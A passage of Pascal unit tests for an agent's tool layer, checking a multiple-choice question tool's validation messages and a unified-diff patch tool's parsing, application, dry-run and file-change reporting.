    for I := 1 to 9 do
    begin
      if I > 1 then
        Big := Big + ',';
      Big := Big + '{"question":"q' + IntToStr(I) + '","options":["a"]}';
    end;
    Big := Big + ']}';
    Ran := RunQuestion(Big, Text, Ok);
    CheckFalse(Ran, 'nine questions capped');
    CheckFalse(Ok, 'not ok');
    TryJsonParse(Big, Doc);
    CheckTrue(Assigned(Doc), 'too-many probe input parses');
    CheckFalse(ParseQuestions(Doc.Root, Qs, Err), 'too-many probe parse fails');
    CheckEqual(QuestionTooManyText(8),
      Err, 'true-path too-many leg equal');
  finally
    ClearQuestionProvider;
  end;
end;

{ P2-124：校验后缀单源直测（十三纯函数，ParseQuestions 题形七腿 + 选项形三腿 +
  ValidateAnswers 三腿 + 无通道/提供者失败双腿生产同调：纯函数同参确定 +
  字面全串十三钉住；改词即十五处生产 + 本腿同红） }
procedure TestQuestionCheckSuffixSingleSource;
begin
  CheckEqual(QuestionMustBeObjectText(0),
    QuestionMustBeObjectText(0),
    'must-be-object wrapper deterministic');
  CheckEqual('question 0 must be an object',
    QuestionMustBeObjectText(0), 'must-be-object leg pinned');
  CheckEqual('question 1 needs non-empty question text',
    QuestionNeedsTextText(1), 'needs-text leg pinned');
  CheckEqual('question 1 needs a non-empty options array',
    QuestionNeedsOptionsText(1), 'needs-options leg pinned');
  CheckEqual('question 0 has too many options (max 12)',
    QuestionTooManyOptionsText(0, 12), 'too-many-options leg pinned');
  CheckEqual('question 0 option 1 is not usable',
    QuestionOptionNotUsableText(0, 1), 'option-not-usable leg pinned');
  CheckEqual('question 0 option 1 must be a string or {label, description}',
    QuestionOptionMustBeStrText(0, 1), 'option-must-be-str leg pinned');
  CheckEqual('question 0 option 1 needs a non-empty label',
    QuestionOptionNeedsLabelText(0, 1), 'option-needs-label leg pinned');
  CheckEqual('question 0 has duplicate option label',
    QuestionDupLabelText(0), 'dup-label leg pinned');
  CheckEqual('question 0 has no selection',
    QuestionNoSelectionText(0), 'no-selection leg pinned');
  CheckEqual('question 0 allows a single selection',
    QuestionSingleSelectionText(0), 'single-selection leg pinned');
  CheckEqual('question 0 selection is not an option',
    QuestionNotOptionText(0), 'not-option leg pinned');
  CheckEqual('question requires an interactive channel (no answer provider); 2 question(s) recorded: q',
    QuestionNoChannelText(2, 'q'), 'no-channel leg pinned');
  CheckEqual('answer provider failed: boom',
    QuestionProviderFailedText('boom'), 'provider-failed leg pinned');
end;

procedure TestQuestionSingleTwo;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
begin
  SetQuestionProvider(@StubAnswerTwo);
  try
    Ran := RunQuestion('{"questions":[{"question":"q?","options":["a","b"]}]}',
      Text, Ok);
    CheckFalse(Ran, 'two selections on single fails');
    CheckFalse(Ok, 'not ok');
  finally
    ClearQuestionProvider;
  end;
end;

{ P2-114：校验前缀单源直测（QuestionErrPrefixText /
  QuestionOptionPrefixText，ParseQuestions 八腿 + ValidateAnswers 六腿
  十四腿生产同调：纯函数同参确定 + 字面全串三钉住 +
  真路缺题腿等值；改前缀即十四处生产 + 本腿同红） }
procedure TestQuestionPrefixSingleSource;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
  Doc: IJsonDocument;
  Qs: TQuestionArray;
  Err: string;
begin
  CheckEqual(QuestionErrPrefixText(0),
    QuestionErrPrefixText(0),
    'question prefix wrapper deterministic');
  CheckEqual('question 0',
    QuestionErrPrefixText(0), 'question prefix pinned');
  CheckEqual('question 0 option 1',
    QuestionOptionPrefixText(0, 1), 'question option prefix pinned');
  CheckEqual('question 1 needs a non-empty options array',
    QuestionErrPrefixText(1) + ' needs a non-empty options array',
    'validate leg shape pinned');
  SetQuestionProvider(@StubAnswerSingle);
  try
    Ran := RunQuestion('{"questions":[{"question":"q?","options":[]}]}',
      Text, Ok);
    CheckFalse(Ran, 'optionless fails');
    CheckFalse(Ok, 'not ok');
    CheckTrue(Pos(QuestionErrPrefixText(0) + ' needs a non-empty options array',
      Text) > 0, 'true-path optionless leg contained');
    TryJsonParse('{"questions":[{"question":"q?","options":[]}]}', Doc);
    CheckTrue(Assigned(Doc), 'prefix probe input parses');
    CheckFalse(ParseQuestions(Doc.Root, Qs, Err), 'prefix probe parse fails');
    CheckEqual(QuestionErrPrefixText(0) + ' needs a non-empty options array',
      Err, 'true-path optionless leg equal');
  finally
    ClearQuestionProvider;
  end;
end;

{ P2-116：空数组文面单源直测（QuestionEmptyArrayText，非数组形 +
  空数组形双腿生产同调：纯函数确定 + 字面全串钉住 + 真路空数组腿等值；
  改词即两处生产 + 本腿同红） }
procedure TestQuestionEmptyArraySingleSource;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
  Doc: IJsonDocument;
  Qs: TQuestionArray;
  Err: string;
begin
  CheckEqual(QuestionEmptyArrayText,
    QuestionEmptyArrayText,
    'question empty-array wrapper deterministic');
  CheckEqual('questions must be a non-empty array',
    QuestionEmptyArrayText, 'empty-array leg pinned');
  SetQuestionProvider(@StubAnswerSingle);
  try
    Ran := RunQuestion('{"questions":[]}',
      Text, Ok);
    CheckFalse(Ran, 'empty array fails');
    CheckFalse(Ok, 'not ok');
    TryJsonParse('{"questions":[]}', Doc);
    CheckTrue(Assigned(Doc), 'empty-array probe input parses');
    CheckFalse(ParseQuestions(Doc.Root, Qs, Err), 'empty-array probe parse fails');
    CheckEqual(QuestionEmptyArrayText,
      Err, 'true-path empty-array leg equal');
  finally
    ClearQuestionProvider;
  end;
end;

{ ── Wave 1 刀 4：补丁工具 ─────────────────────────────────────────────── }

const
  kPatchModify = '--- a/note.txt' + #10 + '+++ b/note.txt' + #10 +
    '@@ -1,3 +1,3 @@' + #10 + ' line one' + #10 + '-line two' + #10 +
    '+LINE TWO' + #10 + ' line three' + #10;
  { M-P2L1 变更集双文件夹具（第二文件独立头，供拆条断言）。 }
  kPatchTwoFiles = '--- a/note.txt' + #10 + '+++ b/note.txt' + #10 +
    '@@ -1,3 +1,3 @@' + #10 + ' line one' + #10 + '-line two' + #10 +
    '+LINE TWO' + #10 + ' line three' + #10 +
    '--- a/other.txt' + #10 + '+++ b/other.txt' + #10 +
    '@@ -1,1 +1,1 @@' + #10 + '-old' + #10 + '+new' + #10;

function RunPatch(const ARoot, APatch: string; ADry: Boolean;
  out AText: string; out AOk: Boolean): Boolean;
var
  Ctx: TToolContext;
  B: IJsonBuilder;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := ARoot;
  B := JsonBuilder(256);
  B.BeginObject;
  B.Key('patch');
  B.Str(APatch);
  if ADry then
  begin
    B.Key('dry_run');
    B.Bool(True);
  end;
  B.EndObject;
  TryJsonParse(B.ToString, Doc);
  CheckTrue(Assigned(Doc), 'patch input parses');
  Result := ToolApplyPatch(Ctx, Doc.Root, Res);
  AOk := Res.Ok;
  if Res.Ok then
    AText := string(Res.Output)
  else
    AText := Res.Error;
end;

function RunPatchFacts(const ARoot, APatch: string; ADry: Boolean;
  out AResult: TToolResult): Boolean;
var
  Ctx: TExecCtx;
  B: IJsonBuilder;
  Doc: IJsonDocument;
begin
  Ctx := Default(TExecCtx);
  Ctx.LogicalRoot := ARoot;
  B := JsonBuilder(256);
  B.BeginObject;
  B.Key('patch'); B.Str(APatch);
  B.Key('dry_run'); B.Bool(ADry);
  B.EndObject;
  CheckTrue(TryJsonParse(B.ToString, Doc), 'patch input parses');
  Result := ToolApplyPatch(Ctx, Doc.Root, AResult);
end;

procedure TestPatchFactsLifecycle;
const
  Patch = '--- /dev/null'#10'+++ b/life.txt'#10'@@ -0,0 +1,1 @@'#10'+one'#10 +
    '--- a/life.txt'#10'+++ b/life.txt'#10'@@ -1,1 +1,1 @@'#10'-one'#10'+two'#10 +
    '--- a/life.txt'#10'+++ /dev/null'#10'@@ -1,1 +0,0 @@'#10'-two'#10;
var
  Root: string;
  R: TToolResult;
  Facts: TFileChanges;
begin
  Root := MakeTmpDir;
  try
    CheckTrue(RunPatchFacts(Root, Patch, False, R), 'apply lifecycle');
    CheckFalse(Exists(PathJoin2(Root, 'life.txt')), 'delete reached disk');
    Facts := DecodeFacts(R);
    CheckEqual(3, Length(Facts.Files), 'one fact per applied operation');
    CheckEqual(0, Facts.Omitted, 'none omitted');
    CheckEqual(Ord(fcaCreate), Ord(Facts.Files[0].Action), 'created');
    CheckTrue(Facts.Files[0].OldKnown and Facts.Files[0].NewKnown, 'known create');
    CheckEqual('', Facts.Files[0].OldText, 'absent create before');
    CheckEqual('one'#10, Facts.Files[0].NewText, 'create actual after');
    CheckEqual(Ord(fcaUpdate), Ord(Facts.Files[1].Action), 'updated');
    CheckEqual('one'#10, Facts.Files[1].OldText, 'update actual before');
    CheckEqual('two'#10, Facts.Files[1].NewText, 'update actual after');
    CheckEqual(Ord(fcaDelete), Ord(Facts.Files[2].Action), 'deleted');
    CheckEqual('two'#10, Facts.Files[2].OldText, 'delete actual before');
    CheckTrue(Facts.Files[2].NewKnown, 'known absent after delete');
    CheckEqual('', Facts.Files[2].NewText, 'delete absent after');
    CheckEqual('{"dry_run":false,"applied":["life.txt","life.txt","life.txt"]}',
      string(R.Output), 'model body unchanged');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestPatchFactsPartialFailure;
var
  Root: string;
  R: TToolResult;
  Facts: TFileChanges;
begin
  Root := MakeTmpDir;
  try
    WriteFileText(PathJoin2(Root, 'note.txt'), 'line one'#10'line two'#10'line three'#10);
    CheckFalse(RunPatchFacts(Root, kPatchTwoFiles, False, R), 'later missing target fails');
    CheckFalse(R.Ok, 'whole result failed');
    CheckTrue(Pos('other.txt', R.Error) > 0, 'failure names later file');
    CheckEqual('line one'#10'LINE TWO'#10'line three'#10,
      ReadFileText(PathJoin2(Root, 'note.txt')), 'first file really applied');
    Facts := DecodeFacts(R);
    CheckEqual(1, Length(Facts.Files), 'only completed file recorded');
    CheckEqual('note.txt', Facts.Files[0].Path, 'completed path');
    CheckEqual('line one'#10'line two'#10'line three'#10, Facts.Files[0].OldText, 'partial before');
    CheckEqual('line one'#10'LINE TWO'#10'line three'#10, Facts.Files[0].NewText, 'partial after');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestPatchFactsNoMutation;
var
  Root, Before: string;
  R: TToolResult;
begin
  Root := MakeTmpDir;
  try
    Before := 'line one'#10'line two'#10'line three'#10;
    WriteFileText(PathJoin2(Root, 'note.txt'), Before);
    CheckTrue(RunPatchFacts(Root, kPatchModify, True, R), 'dry run validates');
    CheckEqual('', string(R.FileChanges), 'dry run has no applied facts');
    CheckEqual(Before, ReadFileText(PathJoin2(Root, 'note.txt')), 'dry run untouched');
    WriteFileText(PathJoin2(Root, 'note.txt'), 'mismatch');
    CheckFalse(RunPatchFacts(Root, kPatchModify, False, R), 'first file mismatch');
    CheckEqual('', string(R.FileChanges), 'zero applied has no facts');
    WriteFileText(PathJoin2(Root, 'note.txt'), 'bin'#0'ary');
    CheckFalse(RunPatchFacts(Root, kPatchModify, False, R), 'binary patch rejected');
    CheckEqual('', string(R.FileChanges), 'binary rejection has no facts');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestPatchFactsEOL;
const
  Patch = '--- a/crlf.txt'#10'+++ b/crlf.txt'#10'@@ -1,1 +1,1 @@'#10'-one'#10'+two'#10 +
    '--- /dev/null'#10'+++ b/fresh.txt'#10'@@ -0,0 +1,1 @@'#10'+fresh'#10;
var
  Root: string;
  R: TToolResult;
  Facts: TFileChanges;
begin
  Root := MakeTmpDir;
  try
    WriteFileText(PathJoin2(Root, 'crlf.txt'), 'one'#13#10);
    CheckTrue(RunPatchFacts(Root, Patch, False, R), 'apply mixed lifecycle');
    CheckEqual('two'#13#10, ReadFileText(PathJoin2(Root, 'crlf.txt')), 'updated CRLF kept');
    CheckEqual('fresh'#10, ReadFileText(PathJoin2(Root, 'fresh.txt')), 'new file has own LF default');
    Facts := DecodeFacts(R);
    CheckEqual('one'#13#10, Facts.Files[0].OldText, 'unmodified old bytes');
    CheckEqual(ReadFileText(PathJoin2(Root, 'crlf.txt')), Facts.Files[0].NewText, 'actual CRLF after');
    CheckEqual(ReadFileText(PathJoin2(Root, 'fresh.txt')), Facts.Files[1].NewText, 'actual create after');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestPatchFactsRawEncoding;
const
  Patch = '--- a/encoded.txt'#10'+++ b/encoded.txt'#10'@@ -1,1 +1,1 @@'#10'-one'#10'+two'#10;
var
  Root, Path: string;
  R: TToolResult;
  Facts: TFileChanges;
begin
  Root := MakeTmpDir;
  Path := PathJoin2(Root, 'encoded.txt');
  try
    WriteFileText(Path, #$EF#$BB#$BF'one'#10);
    CheckTrue(RunPatchFacts(Root, Patch, False, R), 'patch BOM text');
    Facts := DecodeFacts(R);
    CheckTrue(Facts.Files[0].OldKnown, 'UTF8 BOM remains valid text');
    CheckEqual(#$EF#$BB#$BF'one'#10, Facts.Files[0].OldText, 'before is raw BOM bytes');
    CheckEqual('two'#10, Facts.Files[0].NewText, 'after is actual write bytes');
    WriteFileText(Path, #$FF#$FE'o'#0'n'#0'e'#0#10#0);
    CheckTrue(RunPatchFacts(Root, Patch, False, R), 'existing UTF16 patch behavior preserved');
    Facts := DecodeFacts(R);
    CheckFalse(Facts.Files[0].OldKnown, 'binary UTF16 before unknown');
    CheckEqual('', Facts.Files[0].OldText, 'decoded before not presented as raw');
    CheckTrue(Facts.Files[0].Truncated, 'binary before marked incomplete');
    CheckEqual('two'#10, Facts.Files[0].NewText, 'UTF8 actual after');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestPatchFactsTotalBudget;
var
  Root, Patch, Text, Err: string;
  R: TToolResult;
  Facts: TFileChanges;
  I, Complete: Integer;
begin
  Root := MakeTmpDir;
  try
    Text := StringOfChar('z', 49151);
    Patch := '';
    for I := 0 to 7 do
      Patch := Patch + '--- /dev/null'#10'+++ b/f' + IntToStr(I) +
        '.txt'#10'@@ -0,0 +1,1 @@'#10'+' + Text + #10;
    CheckTrue(RunPatchFacts(Root, Patch, False, R), 'large batch applies');
    Facts := DecodeFacts(R);
    CheckEqual(8, Length(Facts.Files), 'all paths kept');
    CheckEqual(0, Facts.Omitted, 'text budget uses unknown side');
    CheckTrue(ValidateFileChanges(Facts, Err), 'aggregate within protocol budget');
    Complete := 0;
    for I := 0 to High(Facts.Files) do
    begin
      CheckEqual(Text + #10, ReadFileText(PathJoin2(Root, 'f' + IntToStr(I) + '.txt')), 'large disk exact');
      CheckTrue(Facts.Files[I].OldKnown, 'create absent remains known');
      if Facts.Files[I].NewKnown then
      begin
        Inc(Complete);
        CheckEqual(Text + #10, Facts.Files[I].NewText, 'complete image only');
      end
      else
      begin
        CheckEqual('', Facts.Files[I].NewText, 'budget unknown contains no prefix');
        CheckTrue(Facts.Files[I].Truncated, 'budget omission marked');
      end;
    end;
    CheckEqual(5, Complete, 'deterministic complete-side budget');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestFileFactsCollectorLimits;
var
  Root, Err: string;
  R: TToolResult;
  Actual, Collected: TFileChanges;
  Change: TFileChange;
  I: Integer;
begin
  Root := MakeTmpDir;
  try
    CheckTrue(RunWriteFacts(Root, 'fact', 'tiny', R), 'real source result');
    Actual := DecodeFacts(R);
    Collected := Default(TFileChanges);
    for I := 1 to kFileChangesMaxFiles + 1 do
      AppendAppliedChange(Collected, Actual.Files[0]);
    Change := Actual.Files[0];
    Change.Path := StringOfChar('p', kFileChangePathMaxBytes + 1);
    AppendAppliedChange(Collected, Change);
    PublishFileChanges(Collected, R);
    Actual := DecodeFacts(R);
    CheckEqual(kFileChangesMaxFiles, Length(Actual.Files), 'count capped');
    CheckEqual(2, Actual.Omitted, 'omitted count');
    CheckTrue(ValidateFileChanges(Actual, Err), 'collector valid');
    Collected := Default(TFileChanges);
    AppendAppliedChange(Collected, Change);
    CheckEqual(0, Length(Collected.Files), 'invalid display path omitted');
    CheckEqual(1, Collected.Omitted, 'invalid path accounted');
    Collected.Omitted := -1;
    PublishFileChanges(Collected, R);
    CheckTrue(R.Ok, 'display publication error preserves success');
    CheckEqual('written 4 bytes', R.Text, 'display error preserves model text');
    CheckEqual('', string(R.FileChanges), 'invalid display degrades to absent');
    Change := CaptureBeforeWrite(Root, 'directory');
    CheckFalse(Change.OldKnown, 'nonregular image unknown without reading');
    Change := CaptureBeforeWrite(PathJoin2(Root, 'missing'), 'missing');
    CompleteFileWrite(Change, '');
    CheckEqual(Ord(fcaCreate), Ord(Change.Action), 'verified absent create');
    CheckTrue(Change.OldKnown and Change.NewKnown, 'empty creation complete');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestPatchParseModify;
var
  Files: TPatchFileArray;
  Err: string;
begin
  CheckTrue(ParseUnifiedPatch(kPatchModify, Files, Err), 'parses');
  CheckEqual(1, Length(Files), 'one file');
  CheckEqual('note.txt', Files[0].OldPath, 'a/ stripped');
  CheckEqual('note.txt', Files[0].NewPath, 'b/ stripped');
  CheckFalse(Files[0].IsCreate, 'not create');
  CheckFalse(Files[0].IsDelete, 'not delete');
  CheckEqual(1, Length(Files[0].Hunks), 'one hunk');
  CheckEqual(1, Files[0].Hunks[0].OldStart, 'old start');
  CheckEqual(3, Files[0].Hunks[0].OldCount, 'old count');
end;

procedure TestPatchParseCreateDelete;
var
  Files: TPatchFileArray;
  Err: string;
  P: string;
begin
  P := '--- /dev/null' + #10 + '+++ b/new.txt' + #10 +
    '@@ -0,0 +1,2 @@' + #10 + '+hello' + #10 + '+world' + #10 +
    '--- a/old.txt' + #10 + '+++ /dev/null' + #10 +
    '@@ -1,1 +0,0 @@' + #10 + '-bye' + #10;
  CheckTrue(ParseUnifiedPatch(P, Files, Err), 'parses: ' + Err);
  CheckEqual(2, Length(Files), 'two files');
  CheckTrue(Files[0].IsCreate, 'first creates');
  CheckEqual('new.txt', Files[0].NewPath, 'create target');
  CheckTrue(Files[1].IsDelete, 'second deletes');
  CheckEqual('old.txt', Files[1].OldPath, 'delete target');
end;

procedure TestPatchParseGarbage;
var
  Files: TPatchFileArray;
  Err: string;
begin
  CheckFalse(ParseUnifiedPatch('just some text' + #10, Files, Err), 'garbage fails');
  CheckTrue(Err <> '', 'reason present');
  CheckFalse(ParseUnifiedPatch('@@ -1 +1 @@' + #10, Files, Err), 'bare hunk fails');
end;

{ P2-118：解析文面单源直测（九纯函数，ParseUnifiedPatch 九腿生产同调：
  纯函数同参确定 + 字面全串钉住 + 真路野行腿等值；
  改词即九处生产 + 本腿同红） }
procedure TestPatchParseTextSingleSource;
var
  Files: TPatchFileArray;
  Err: string;
begin
  CheckEqual(PatchTooManyFilesText(32),
    PatchTooManyFilesText(32),
    'parse too-many wrapper deterministic');
  CheckEqual('too many files in patch (max 32)',
    PatchTooManyFilesText(32), 'too-many leg pinned');
  CheckEqual('patch too large (max 1048576 bytes)',
    PatchTooLargeText(1048576), 'too-large leg pinned');
  CheckEqual('+++ without --- header',
    PatchNoHeaderPairText, 'no-header-pair leg pinned');
  CheckEqual('both sides /dev/null',
    PatchBothDevNullText, 'both-devnull leg pinned');
  CheckEqual('hunk without file header',
    PatchHunkNoFileText, 'hunk-no-file leg pinned');
  CheckEqual('bad hunk header: @@ x',
    PatchBadHunkHeaderText('@@ x'), 'bad-header leg pinned');
  CheckEqual('bad hunk body line: ?x',
    PatchBadHunkBodyText('?x'), 'bad-body leg pinned');
  CheckEqual('unexpected line outside hunk: zzz',
    PatchUnexpectedLineText('zzz'), 'wild-line leg pinned');
  CheckEqual('patch contains no files',
    PatchNoFilesText, 'no-files leg pinned');
  CheckFalse(ParseUnifiedPatch('just some text' + #10, Files, Err), 'garbage fails');
  CheckEqual(PatchUnexpectedLineText('just some text'),
    Err, 'true-path wild-line leg equal');
end;

{ P2-121：装配目标后缀单源直测（三纯函数，ToolApplyPatch 读/删/写失败
  三对六腿生产同调：纯函数同参确定 + 字面全串三钉住；
  改词即六处生产 + 本腿同红） }
procedure TestPatchTargetSuffixSingleSource;
begin
  CheckEqual(PatchReadFailedText('note.txt'),
    PatchReadFailedText('note.txt'),
    'read-failed wrapper deterministic');
  CheckEqual('read failed: note.txt',
    PatchReadFailedText('note.txt'), 'read leg pinned');
  CheckEqual('delete failed: note.txt',
    PatchDeleteFailedText('note.txt'), 'delete leg pinned');
  CheckEqual('write failed: note.txt',
    PatchWriteFailedText('note.txt'), 'write leg pinned');
end;

{ P2-122：装配剩余单源直测（八纯函数，ToolApplyPatch 空串/无目标/越根/
  已存/缺失/超大/二进制拒/兜底八腿生产同调：纯函数同参确定 + 字面全串八钉住；
  改词即八处生产 + 本腿同红） }
procedure TestPatchAssemblyRemainSingleSource;
begin
  CheckEqual(PatchEmptyStringText,
    PatchEmptyStringText,
    'empty-string wrapper deterministic');
  CheckEqual('patch must be a non-empty string',
    PatchEmptyStringText, 'empty-string leg pinned');
  CheckEqual('file 0 has no target path',
    PatchNoTargetPathText(0), 'no-target leg pinned');
  CheckEqual('path outside logical root: note.txt',
    PatchOutsideRootText('note.txt'), 'outside-root leg pinned');
  CheckEqual('create target already exists: note.txt',
    PatchCreateExistsText('note.txt'), 'create-exists leg pinned');
  CheckEqual('target not found: note.txt',
    PatchTargetNotFoundText('note.txt'), 'not-found leg pinned');
  CheckEqual('target too large: note.txt',
    PatchTargetTooLargeText('note.txt'), 'too-large leg pinned');
  CheckEqual('binary file refused: note.txt',
    PatchBinaryRefusedText('note.txt'), 'binary-refused leg pinned');
  CheckEqual('apply failed: boom',
    PatchApplyFailedText('boom'), 'apply-failed leg pinned');
end;

{ P2-123：应用后缀单源直测（五纯函数，ApplyPatchToLines 四腿 + ToolApplyPatch
  目标错组合一腿生产同调：纯函数同参确定 + 字面全串五钉住 + 真路失配腿等值；
  改词即五处生产 + 本腿同红） }
procedure TestPatchApplySuffixSingleSource;
var
  Orig, NewOut: TStringArray;
  OrigEnds, NewEnds: Boolean;
  Files: TPatchFileArray;
  Err: string;
begin
  CheckEqual(PatchStartsOutsideText(0),
    PatchStartsOutsideText(0),
    'starts-outside wrapper deterministic');
  CheckEqual('hunk 0 starts outside file',
    PatchStartsOutsideText(0), 'starts-outside leg pinned');
  CheckEqual('hunk 0 has empty body line',
    PatchEmptyBodyLineText(0), 'empty-body leg pinned');
  CheckEqual('hunk 1 context mismatch at line 2',
    PatchContextMismatchText(1, 2), 'context-mismatch leg pinned');
  CheckEqual('hunk 1 removal mismatch at line 2',
    PatchRemovalMismatchText(1, 2), 'removal-mismatch leg pinned');
  CheckEqual('note.txt: boom',
    PatchTargetErrText('note.txt', 'boom'), 'target-err leg pinned');
  SplitPatchText('line one' + #10 + 'CHANGED' + #10 + 'line three' + #10,
    Orig, OrigEnds);
  CheckTrue(ParseUnifiedPatch(kPatchModify, Files, Err), 'parses');
  CheckFalse(ApplyPatchToLines(Orig, OrigEnds, Files[0], NewOut, NewEnds, Err),
    'mismatch fails');
  CheckEqual(PatchRemovalMismatchText(0, 2),
    Err, 'true-path removal-mismatch leg equal');
end;

procedure TestPatchApplyModify;
var
  Orig, NewOut: TStringArray;
  OrigEnds, NewEnds: Boolean;
  Files: TPatchFileArray;
  Err: string;
begin
  SplitPatchText('line one' + #10 + 'line two' + #10 + 'line three' + #10,
    Orig, OrigEnds);
  CheckTrue(ParseUnifiedPatch(kPatchModify, Files, Err), 'parses');
  CheckTrue(ApplyPatchToLines(Orig, OrigEnds, Files[0], NewOut, NewEnds, Err),
    'applies: ' + Err);
  CheckEqual('line one' + #10 + 'LINE TWO' + #10 + 'line three' + #10,
    JoinPatchLines(NewOut, NewEnds), 'content exact');
end;

procedure TestPatchApplyMismatch;
var
  Orig, NewOut: TStringArray;
  OrigEnds, NewEnds: Boolean;
  Files: TPatchFileArray;
  Err: string;
begin
  SplitPatchText('line one' + #10 + 'CHANGED' + #10 + 'line three' + #10,
    Orig, OrigEnds);
  CheckTrue(ParseUnifiedPatch(kPatchModify, Files, Err), 'parses');
  CheckFalse(ApplyPatchToLines(Orig, OrigEnds, Files[0], NewOut, NewEnds, Err),
    'mismatch fails');
  CheckTrue(Pos('mismatch', Err) > 0, 'mismatch reason');
end;

{ P2-115：应用前缀单源直测（PatchHunkPrefixText，ApplyPatchToLines 四腿
  生产同调：纯函数同参确定 + 字面全串钉住 + 真路失配腿等值；
  改前缀即四处生产 + 本腿同红） }
procedure TestPatchHunkPrefixSingleSource;
var
  Orig, NewOut: TStringArray;
  OrigEnds, NewEnds: Boolean;
  Files: TPatchFileArray;
  Err: string;
begin
  CheckEqual(PatchHunkPrefixText(0),
    PatchHunkPrefixText(0),
    'patch hunk prefix wrapper deterministic');
  CheckEqual('hunk 0',
    PatchHunkPrefixText(0), 'hunk prefix pinned');
  SplitPatchText('line one' + #10 + 'CHANGED' + #10 + 'line three' + #10,
    Orig, OrigEnds);
  CheckTrue(ParseUnifiedPatch(kPatchModify, Files, Err), 'parses');
  CheckFalse(ApplyPatchToLines(Orig, OrigEnds, Files[0], NewOut, NewEnds, Err),
    'mismatch fails');
  CheckEqual(PatchHunkPrefixText(0) + ' removal mismatch at line 2',
    Err, 'true-path removal leg equal');
end;

procedure TestPatchApplyOffset;
var
  Orig, NewOut: TStringArray;
  OrigEnds, NewEnds: Boolean;
  Files: TPatchFileArray;
  Err: string;
  P: string;
begin
  P := '--- a/f.txt' + #10 + '+++ b/f.txt' + #10 +
    '@@ -3,2 +3,2 @@' + #10 + ' c' + #10 + '-d' + #10 + '+D' + #10;
  SplitPatchText('a' + #10 + 'b' + #10 + 'c' + #10 + 'd' + #10,
    Orig, OrigEnds);
  CheckTrue(ParseUnifiedPatch(P, Files, Err), 'parses');
  CheckTrue(ApplyPatchToLines(Orig, OrigEnds, Files[0], NewOut, NewEnds, Err),
    'applies: ' + Err);
  CheckEqual('a' + #10 + 'b' + #10 + 'c' + #10 + 'D' + #10,
    JoinPatchLines(NewOut, NewEnds), 'gap copied');
end;

procedure TestPatchNewline;
var
  Orig, NewOut: TStringArray;
  OrigEnds, NewEnds: Boolean;
  Files: TPatchFileArray;
  Err: string;
  P: string;
begin
  P := '--- a/f.txt' + #10 + '+++ b/f.txt' + #10 +
    '@@ -1,1 +1,1 @@' + #10 + '-x' + #10 + '+y' + #10;
  SplitPatchText('x', Orig, OrigEnds);
  CheckFalse(OrigEnds, 'no trailing NL detected');
  CheckTrue(ParseUnifiedPatch(P, Files, Err), 'parses');
  CheckTrue(ApplyPatchToLines(Orig, OrigEnds, Files[0], NewOut, NewEnds, Err),
    'applies');
  CheckEqual('y', JoinPatchLines(NewOut, NewEnds), 'no trailing NL kept');
end;

procedure TestPatchDryRun;
var
  Root, Text, After: string;
  Ok: Boolean;
begin
  Root := MakeTmpDir;
  try
    WriteFileText(PathJoinN([Root, 'note.txt']),
      'line one' + #10 + 'line two' + #10 + 'line three' + #10, PermDefault);
    CheckTrue(RunPatch(Root, kPatchModify, True, Text, Ok), 'dry runs');
    CheckTrue(Ok, 'dry ok');
    CheckTrue(Pos('"dry_run":true', Text) > 0, 'dry flag echoed');
    CheckTrue(Pos('note.txt', Text) > 0, 'target listed');
    After := ReadFileText(PathJoinN([Root, 'note.txt']));
    CheckEqual('line one' + #10 + 'line two' + #10 + 'line three' + #10,
      After, 'file untouched');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestPatchRoundtrip;
var
  Root, Text, After: string;
  Ok: Boolean;
begin
  Root := MakeTmpDir;
  try
    WriteFileText(PathJoinN([Root, 'note.txt']),
      'line one' + #10 + 'line two' + #10 + 'line three' + #10, PermDefault);
    CheckTrue(RunPatch(Root, kPatchModify, False, Text, Ok), 'applies');
    CheckTrue(Ok, 'ok');
    CheckTrue(Pos('note.txt', Text) > 0, 'target in output');
    After := ReadFileText(PathJoinN([Root, 'note.txt']));
    CheckEqual('line one' + #10 + 'LINE TWO' + #10 + 'line three' + #10,
      After, 'file patched');
  finally
    CleanupTmpDir(Root);
  end;
end;

{ M-P2L1 变更集对象：拆条/整批/逐文件三用例。 }
procedure TestChangeSetBuildSplits;
var
  CS: TChangeSet;
  Err: string;
  Files: TPatchFileArray;
begin
  CheckTrue(ChangeSetBuild(kPatchTwoFiles, CS, Err), 'builds: ' + Err);
  CheckEqual(Int64(2), Int64(Length(CS)), 'two entries');
  CheckEqual('note.txt', CS[0].Path, 'first path');
  CheckEqual('other.txt', CS[1].Path, 'second path');
  CheckFalse(CS[0].Approved, 'unapproved by default');
  CheckFalse(CS[1].Approved, 'unapproved by default');
  CheckEqual(Int64(2), Int64(ChangeSetPendingCount(CS)), 'pending 2');
  { 片段可回喂解析器（双向兼容）：每条独立成合法单文件 patch。 }
  CheckTrue(ParseUnifiedPatch(CS[0].PatchText, Files, Err), 'frag0 reparses');
  CheckEqual(Int64(1), Int64(Length(Files)), 'frag0 one file');
  CheckTrue(ParseUnifiedPatch(CS[1].PatchText, Files, Err), 'frag1 reparses');
  CheckFalse(ChangeSetBuild('just some text' + #10, CS, Err), 'garbage fails');
  CheckEqual(Int64(0), Int64(Length(CS)), 'no half set');
end;

procedure TestPatchTargetsMissingTarget;
var
  CS: TChangeSet;
  Err: string;
begin
  CheckFalse(ChangeSetBuild('--- a/missing.txt' + #10, CS, Err),
    'changeset rejects a parsed file without an execution target');
  CheckEqual(Int64(0), Int64(Length(CS)), 'invalid target leaves no change set');
  CheckEqual(PatchNoTargetPathText(0), Err, 'target error matches execution');
end;

const
  kPatchTargetMix =
    '--- /dev/null'#10'+++ b/created.txt'#10'@@ -0,0 +1,1 @@'#10'+one'#10 +
    '--- a/unused-old.txt'#10'+++ b/updated.txt'#10'@@ -1,1 +1,1 @@'#10'-old'#10'+new'#10 +
    '--- a/deleted.txt'#10'+++ /dev/null'#10'@@ -1,1 +0,0 @@'#10'-gone'#10 +
